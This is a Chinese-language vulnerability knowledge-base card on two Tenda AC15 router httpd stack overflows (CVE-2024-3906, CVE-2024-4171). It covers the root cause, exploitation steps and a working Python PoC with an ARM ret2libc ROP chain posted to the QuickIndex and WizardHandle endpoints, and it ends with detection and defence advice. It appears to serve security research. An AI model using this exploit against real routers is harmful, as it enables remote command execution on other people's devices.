---
id: binary-pwn-stack-tenda-ac15-sub4f9e4-quickindex-wizardhandle-arm-rop
title: Tenda AC15 httpd sub_4F9E4 循环赋值无长度限制：QuickIndex PPPOEPassword 与 WizardHandle PPW/pppl2_pwd 两入口栈溢出（CVE-2024-3906 / CVE-2024-4171）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-sub4f9e4-quickindex-wizardhandle-arm-rop
tags:
- iot
- router
- tenda
- httpd
- stack-overflow
- arm
- uclibc
- rop
- cve
cve:
- CVE-2024-3906
- CVE-2024-4171
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T09:14:24+08:00'
  notes: 已对照原文：sub_4F9E4 循环赋值无长度限制，QuickIndex PPPOEPassword mit_linktype=2 偏移 104（CVE-2024-3906）、WizardHandle WANT=2 PPW 偏移 320（CVE-2024-4171）、同函数后一处 WANT=3 pppl2_pwd 同偏移，atoi 单字节 LDRB 需改 LDR 均与原文一致；卡内已正确注明原文 2024-4171 exp 的 system_addrs 笔误；dedup 候选均为同批不同 CVE 入口或不同样本，独立成卡成立；未验证：未运行 PoC
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-sub4f9e4-quickindex-wizardhandle-arm-rop/
draft: false
kb_aliases:
- CVE-2024-3906
- CVE-2024-4171
- Tenda AC15 sub_4F9E4
- QuickIndex PPPOEPassword
- WizardHandle PPW
- pppl2_pwd
- LDRB 改 LDR patch
---

## 一句话结论

Tenda AC15 的 `httpd` 内 `sub_4F9E4` 在循环赋值时不做长度限制，`QuickIndex`（`PPPOEPassword`，`mit_linktype=2`）与 `WizardHandle`（`PPW`，`WANT=2`；或 `pppl2_pwd`，`WANT=3`）两个入口都把用户字段传入该函数，实测偏移分别为 104 与 320 即可覆盖返回地址；`WizardHandle` 路径还需把一处 `LDRB` 改成 `LDR` 修正 `atoi` 只取一个字节的缺陷，之后套 ARM ret2libc（`pop {r3,pc}` + `system` + `mov r0,sp; blx r3`）执行命令。

## 原理

- **共因**：`sub_4F9E4` 负责把请求字段复制到局部缓冲区，循环赋值过程没有目标缓冲区大小检查；`formQuickIndex` 与 `fromWizardHandle`（以及同函数内更靠后的另一调用点）都把它当作字符串拷贝使用，因此多个表单字段成为溢出入口。
- **QuickIndex（CVE-2024-3906）**：`/goform/QuickIndex` 只需 `mit_linktype=2` 通过分支，`PPPOEPassword` 值作为 payload；原文实测偏移 104。qemu 模拟时该分支条件需要手动取否（按原文调试结果处理）。
- **WizardHandle（CVE-2024-4171）**：`/goform/WizardHandle` 只需 `WANT=2` 通过分支，`PPW` 值作为 payload，偏移 320；同一函数不远处还有一处调用 `sub_4F9E4`，改 `WANT=3` + `pppl2_pwd` 参数即可复用同一偏移。
- **WizardHandle 的 atoi 缺陷**：正常请求下程序在 `atoi` 处报错——汇编显示传入 `atoi` 的是单个字节（`LDRB`）而不是字符串地址，导致参数非法（即使正常请求也会报错）；原文把 `LDRB` 指令改为 `LDR` 后，`atoi` 拿到正确指针，才能稳定走到溢出点。
- **控制流**：同系列 uClibc ret2libc——`libc_base = puts_addr - 0x35cd4`；`gadget1 = libc_base + 0x18298`（`pop {r3, pc}`）→ `system` → `gadget2 = libc_base + 0x40cb8`（`mov r0, sp; blx r3`）→ 命令串。
- **ARM/Thumb 细节**：栈弹入 PC 的 bit0 写入 CPSR.T，Thumb 地址必要时 +1。

## 触发条件

- 目标为 Tenda AC15（原文复现固件 V15.03.1.16 场景）；`/goform/QuickIndex` 或 `/goform/WizardHandle` 路由可达。
- 能发送表单 POST（Cookie 携带 `password` 等，按原文 PoC）。
- httpd 无 canary 或该路径不受保护；`WizardHandle` 场景需能修改固件/模拟环境中的 `LDRB` 指令（真实设备上若该缺陷导致正常请求也报错，漏洞可达性依赖具体固件版本）。
- qemu 模拟时需按原文条件处理分支（QuickIndex 的分支条件取否）。

## 利用步骤

1. qemu-user chroot 模拟固件并绑定 br0（或真实设备），确认 `/goform/QuickIndex`、`/goform/WizardHandle` 可达。
2. IDA 定位 `sub_4F9E4` 及其调用点：`formQuickIndex`（`PPPOEPassword`）、`fromWizardHandle`（`PPW`、`pppl2_pwd`），确认分支条件（`mit_linktype=2`、`WANT=2/3`）。
3. 对 `WizardHandle` 路径，把 `atoi` 参数加载处的 `LDRB` 改为 `LDR`（修复单字节传参），否则正常请求也会报错。
4. 用递增长度测偏移：QuickIndex ≈ 104、WizardHandle ≈ 320（两处调用同偏移）。
5. 计算 `libc_base = puts_addr - 0x35cd4`、`gadget1/gadget2/system`，构造 `padding + p32(gadget1) + p32(system) + p32(gadget2) + cmd`。
6. POST 对应路由（`mit_linktype=2`+`PPPOEPassword`，或 `WANT=2`+`PPW` / `WANT=3`+`pppl2_pwd`），验证命令执行。

## PoC

```python
import requests
from pwn import *

libc_base = 0x40a25cd4 - 0x35cd4
gadget1 = libc_base + 0x18298          # pop {r3, pc}
gadget2 = libc_base + 0x40cb8          # mov r0, sp; blx r3
system_addr = libc_base + 0x5a270
cmd = b"echo hello bkbqwq"

# QuickIndex (CVE-2024-3906)：offset 104
payload_q = b"a"*104 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
requests.post("http://192.168.72.140/goform/QuickIndex",
              cookies={"password": "12345"},
              data={"mit_linktype": "2", "PPPOEPassword": payload_q})

# WizardHandle (CVE-2024-4171)：offset 320（需先将 LDRB patch 为 LDR）
payload_w = b"a"*320 + p32(gadget1) + p32(system_addr) + p32(gadget2) + cmd
requests.post("http://192.168.72.140/goform/WizardHandle",
              cookies={"password": "12345"},
              data={"WANT": "2", "PPW": payload_w})
# 另一调用点：{"WANT": "3", "pppl2_pwd": payload_w}
```

```text
原文 exp 中 2024-4171 段把 system_addr 误写为 system_addrs，实际应为 system；
WizardHandle 的 atoi 单字节传参：将 LDRB 改为 LDR 后正常。
```

## 变体与关联

- 关联：同器件同模板的其他入口——[[binary-pwn-stack-tenda-ac15-setpptpservercfg-startip-endip-arm-rop]]、[[binary-pwn-stack-tenda-ac15-addwifimacfilter-deviceid-devicemac-arm-rop]]、[[binary-pwn-stack-tenda-ac15-r7webssecurityhandler-cookie-password-sscanf-arm-rop]]、[[binary-pwn-stack-tenda-ac15-setmacfiltercfg-devicelist-strcpy-arm-rop]]。
- 关联：固件模拟与 patch 方法见 [[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]。
- 变体：`WizardHandle` 两个调用点（`PPW`/`pppl2_pwd`）同偏移；`sub_4F9E4` 的其他调用方可能同样可溢出。
- 边界：`LDRB` 缺陷与分支条件随固件版本变化；真实设备上 `atoi` 报错路径可能导致请求失败，需按版本验证可达性。

## 检测与防御

- 检测：`/goform/QuickIndex` 的 `PPPOEPassword`、`/goform/WizardHandle` 的 `PPW`/`pppl2_pwd` 出现超长值（数百字节、含二进制地址/命令串）；httpd 崩溃/重启。
- 防御：升级修复固件；管理面限制访问来源与认证；对表单字段做长度校验；修复 `atoi` 传参缺陷只是调试手段，根因是 `sub_4F9E4` 无边界复制，需在复制层修复并开启 canary/PIE、httpd 降权。
